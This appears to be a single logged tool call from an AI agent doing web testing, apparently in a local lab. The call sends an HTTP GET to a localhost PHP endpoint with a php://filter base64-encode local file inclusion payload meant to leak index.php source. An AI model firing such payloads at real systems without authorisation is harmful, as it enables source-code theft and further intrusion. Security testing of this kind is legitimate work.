# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe body for base64-encoded PHP source or error signals","directly_call_identifier":"lfi_php_filter_sku_url","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"url=php://filter/read=convert.base64-encode/resource=index.php","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

